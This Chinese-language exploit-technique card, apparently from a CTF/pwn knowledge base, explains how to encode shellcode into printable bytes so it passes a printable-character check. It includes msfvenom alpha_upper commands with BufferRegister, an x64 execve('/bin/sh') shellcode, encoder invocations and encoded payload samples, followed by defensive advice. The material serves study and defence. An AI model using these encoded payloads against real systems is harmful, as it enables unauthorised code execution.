---
id: binary-pwn-stack-printable-shellcode-alpha-upper-bufferregister-x64-shellcode-encoder
title: 可打印字符检查下的 shellcode 编码：x86 用 msfvenom x86/alpha_upper 并指定 BufferRegister 定位，x64 用 ecx86/shellcode_encoder 按 rax+29 生成纯可打印两阶段载荷
type: scenario
domain: binary
path: binary/pwn/stack
technique: printable-shellcode-alpha-upper-bufferregister-x64-shellcode-encoder
tags:
- pwn
- shellcode
- encoder
- alphanumeric
- printable
- alpha-upper
- x86
- x64
- msfvenom
- badchars
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1298
  verified_at: '2026-12-15T08:07:37+08:00'
  notes: 已对照原文全文核对（原文无图片）：is_printable 拒 <=31 或 127、mmap RWX+read+去换行+call *%0 桩与 printable.c 一致；x86 msfvenom -e x86/alpha_upper 必须 BufferRegister=eax（否则定位桩不可打印）、内置 exec 与 stdin 两种用法及 103 字节示例一致；msf 当时无 x64 alpha_upper；x64 用 ecx86/shellcode_encoder python2 main.py shellcode rax+29，输入 27 字节 execve /bin/sh，stage2/stage3、jump at +408、preamble PPTAYAXVI31VXXXf-cof-@Hf-@HPZ(29B)、476+29=505、printable64 实测 id 均与原文一致。原文未给受影响版本（工具/环境非版本），未设 affected_versions；无 CVE；dedup 仅自匹配，其余候选（ALPHA3 seccomp ORW、win32 自定义解码器、ae64 ORW、alpha_mixed 栈溢出）为不同编码器/场景非同链，dedup_review 成立；无 sources；domain=binary 与 path 首段一致；标题/别名/正文无赛事名；未复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-printable-shellcode-alpha-upper-bufferregister-x64-shellcode-encoder/
draft: false
kb_aliases:
- 可打印 shellcode
- 字母数字 shellcode 编码
- alpha_upper 编码
- BufferRegister=eax
- shellcode_encoder
- printable shellcode
- 可打印字符过滤绕过
---

## 一句话结论

当程序把输入读进 RWX 内存并只允许可打印字符（如 `s[i] <= 31 || s[i] == 127` 即拒，等价只收 0x20–0x7E）后再 `call` 执行时，可用编码器把普通 shellcode 变为全可打印：x86 用 `msfvenom -e x86/alpha_upper BufferRegister=<寄存器>`（必须显式给 BufferRegister，否则编码器自带的位置探测指令不是可打印字符），x64 因 msf 无 alpha_upper，用 `ecx86/shellcode_encoder` 的 `python2 main.py shellcode rax+29`（给出 shellcode 地址表达式），生成带可打印 preamble 的两阶段编码载荷。

## 原理

- **检查逻辑**：示例 `printable.c` 用 `mmap(NULL,0x1000,PROT_READ|PROT_WRITE|PROT_EXEC,...)` 读入输入，`is_printable` 遍历所有字节，遇到 `<=31`（控制字符）或 `==127`（DEL）就拒绝，然后 `asm("call *%0" ::"r"(buf))` 直接调用输入缓冲区。因此 payload 每个字节必须落在 0x20–0x7E（可打印 ASCII）；普通 shellcode 含 0x00、0x89 等字节会被绊住。
- **x86（msfvenom alpha_upper）**：`x86/alpha_upper` 是 Alpha2 Alphanumeric Uppercase Encoder，把任意机器码编码成字母数字（0-9A-Z）字节，天然落在可打印范围。两种用法：
  - 内置 payload：`msfvenom -a x86 --platform linux -p linux/x86/exec CMD="/bin/sh" -e x86/alpha_upper BufferRegister=eax -f python`；
  - 编码自写 shellcode：`cat shellcode | msfvenom -a x86 --platform linux -e x86/alpha_upper BufferRegister=eax`。
- **为什么必须给 BufferRegister**：编码后的解码器需要在运行时知道「自己（编码数据）的起始地址」才能定位并解码。若不指定 `BufferRegister`，编码器会自己生成几条指令来定位当前位置，但那几条指令不是可打印字符，会直接被检查拒绝；`BufferRegister` 告诉编码器「入口时该寄存器已指向 shellcode 起始」，即可省去非可打印定位桩，纯字母数字载荷就能自解码。
- **x64（ecx86/shellcode_encoder）**：文章写作时（2019-07）msf 尚无 x64 的 alpha_upper，改用 GitHub 项目 `ecx86/shellcode_encoder`，同样要求先知道 shellcode 地址（相对寄存器表达式），用法 `python2 main.py shellcode rax+29`：
  - 输入是 27 字节 x64 execve(`/bin/sh`) shellcode（`48 b8 "/bin/sh\0" 50 48 89 e7 48 31 f6 48 f7 e6 b8 3b 00 00 00 0f 05`）。
  - 工具先做 stage2 展开编码（每个 4 字节机码块展开成可打印块）再做 stage3 乘性编码，并在 +408 处拼跳转；然后为「rdx ← rax+29」生成 29 字节可打印 preamble（`PPTAYAXVI31VXXXf-cof-@Hf-@HPZ`）。
  - 结果：原长 27 → 编码 476 + preamble 29 = 505 字节全可打印串；入口时若 rax 指向编码串起始，preamble 会算出 rdx（解码循环用）并跳入解码器，逐层还原后执行原 shellcode。
- **为什么能过检查**：alpha 编码族（x86 alpha_upper / x64 shellcode_encoder）的输出字节全集都是可打印 ASCII；解码逻辑本身用指令与数据自举（利用寄存器中已知的自身地址），不需要在 payload 里放任何控制字符。UTF-8 检查等同类限制同理（更严时可考虑 unicode 编码器）。

## 触发条件

- 程序把输入读入可执行内存并 `call`/`jmp` 执行，但执行前做「可打印字符 / UTF-8 / 字母数字」之类检查（示例 `is_printable` 仅允许 0x20–0x7E）。
- 执行时某个寄存器已知指向 shellcode 起始（x86 需与 `BufferRegister` 一致，如 eax；x64 工具参数要用入口时指向编码串的寄存器表达式，如 `rax+29`）。
- 本地能运行 msfvenom（x86）或 Python2 + shellcode_encoder（x64）；目标为 Linux x86/x64 且无其他缓解（或已具备可执行输入条件）。

## 利用步骤

1. 读检查桩确认允许字节集与执行方式（示例 `printable.c`：<=31 或 127 拒绝，RWX mmap 后 `call *reg`」，注意 `call *%0` 使用哪个寄存器由编译器约束决定，需按实际汇编确认）。
2. 准备原始 shellcode（可用 msfvenom 生成，或手写如 execve(/bin/sh) 27 字节）。
3. x86：用 `msfvenom ... -e x86/alpha_upper BufferRegister=<指向payload的寄存器>`（内置 payload 或 stdin 自写）生成纯字母数字 shellcode；检查每个字节都在 0x20–0x7E。
4. x64：用 `python2 main.py shellcode rax+29`（`rax+29` 是入口时 shellcode 起始地址相对 rax 的表达式，若入口寄存器/偏移不同需相应调整），得到 preamble+编码串；核对长度（27→505）和全可打印。
5. 把编码后的字符串发给目标（示例程序读一行并去掉末尾 `\n`）。
6. 目标通过检查后 `call` 执行到 preamble/解码器，还原并执行原始 shellcode（示例中取得 `id` 输出）。

## PoC

```c
// printable.c（原文示例校验桩：只允许 0x20-0x7E，mmap RWX 后直接 call）
int is_printable(char *s, int length) {
    for (int i = 0; i < length; i ++)
        if (s[i] <= 31 || s[i] == 127) return 0;
    return 1;
}
// main: mmap(RWX) -> read(0, buf, 0x1000) -> 去末尾 '\n' -> is_printable ->
//       asm("call *%0" ::"r"(buf));
```

```text
# x86：msfvenom 内置 payload / stdin 自写 shellcode
msfvenom -a x86 --platform linux -p linux/x86/exec CMD="/bin/sh" -e x86/alpha_upper BufferRegister=eax -f python
cat shellcode | msfvenom -a x86 --platform linux -e x86/alpha_upper BufferRegister=eax
# 输出示例（103 字节全可打印）：
# PYIIIIIIIIIIQZVTX30VX4AP0A3HH0A00ABAABTAAQ2AB2BB0BBXP8ACJJIRJ4K68J90RCXVO6O43E82HVOE2SYBNMYKS01XIHMMPAA

# x64：ecx86/shellcode_encoder（输入 27 字节 execve('/bin/sh')）
python2 main.py shellcode rax+29
# Original length: 27
# Encoded length:  476
# Preamble length: 29   (rdx <- rax+29)
# Total length:    505
# 首部: PPTAYAXVI31VXXXf-cof-@Hf-@HPZ...
```

说明：PoC 为原文命令与示例输出摘录（`printable.c` 为原文桩代码简化），原文在 printable32/printable64 上实际运行取得 `id` 输出；本卡未复跑，寄存器/偏移需按目标入口现场调整。

## 变体与关联

- 变体：x86 还可用 `x86/alpha_mixed`（大小写混合字母数字）；`x64` 编码也可用 msf 的 `x64/xor_dynamic` 等（若过滤只看 UTF-8 或其他约束时）。
- 变体：更严白名单（手写可见字符 shellcode、自修改、借现场寄存器）见关联卡；UTF-8 编码检查场景可考虑 unicode_mixed/unicode_upper 编码器（x86）。
- 关联：[[binary-pwn-stack-win32-ascii-charset-jmp-esp-alpha-mixed]]（Windows 栈溢出 + alpha_mixed BufferRegister=ESP 同类）、[[binary-pwn-stack-win32-visible-char-custom-decoder-sub-push]]、[[ctf-pwn-visible-char-shellcode-self-modify-int80]]、[[ctf-pwn-visible-char-ae64-rdx-base-openat-sendfile-orw]]（可见字符白名单手写编码）。
- 边界：`BufferRegister`/地址表达式必须与入口时寄存器实际值一致，否则解码器定位错；msf 当时无 x64 alpha_upper；若检查限制为字母数字子集（alpha_upper 输出用数字+大写，可能与某些白名单不兼容）或禁止执行输入内存则需换其他路线。

## 检测与防御

- 这是 exploit-dev / CTF 侧的可打印 shellcode 编码手法，非直接攻击链。
- 防御视角：不要以「可打印字符检查」作为安全边界（所有机器码都可编码成可打印串）；避免把输入放到可执行内存（RWX）并直接 call；使用 W^X/NX、seccomp、最小权限；检测对 mmap RWX + read + 跳转执行的服务/进程；输入中出现长串纯字母数字且熵高的载荷可作为线索。
